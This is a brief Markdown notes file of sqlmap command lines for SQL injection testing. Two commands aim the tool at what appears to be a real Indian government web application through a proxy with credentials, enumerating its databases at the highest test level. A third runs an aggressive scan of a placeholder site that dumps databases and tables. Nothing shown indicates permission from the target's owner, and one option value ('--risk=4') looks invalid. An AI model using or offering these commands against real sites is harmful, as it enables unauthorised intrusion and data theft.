# SQLMAP commands

### Access through proxy with user credentials
```
psj@ubuntu:~/Downloads/sqlmap_project$ python sqlmap.py --proxy="http://192.168.2.1:8080" --auth-type=Basic --auth-cred=xxx:xxx -u http://www.amd.gov.in/app16/ -b --time-sec=15 --level=5
```

### Enumerate and detect database
```
psj@ubuntu:~/Downloads/sqlmap_project$ python sqlmap.py --proxy="http://192.168.2.1:8080" --auth-type=Basic --auth-cred=xxx:xxx -u http://www.amd.gov.in/app16/ -b --time-sec=15 --level=5 --dbs --user-agent=SQLMAP
```

### Scan a site for vulnerabilities
``` 
psj@ubuntu:~/Downloads/sqlmap_project$ python sqlmap.py -v 2 --url=http://mysite.com/index --user-agent=SQLMAP --delay=1 --timeout=15 --retries=2 
--keep-alive --threads=5 --eta --batch --dbms=MySQL --os=Linux --level=5 --risk=4 --banner --is-dba --dbs --tables --technique=BEUST 
-s /tmp/scan_report.txt --flush-session -t /tmp/scan_trace.txt --fresh-queries > /tmp/scan_out.txt
```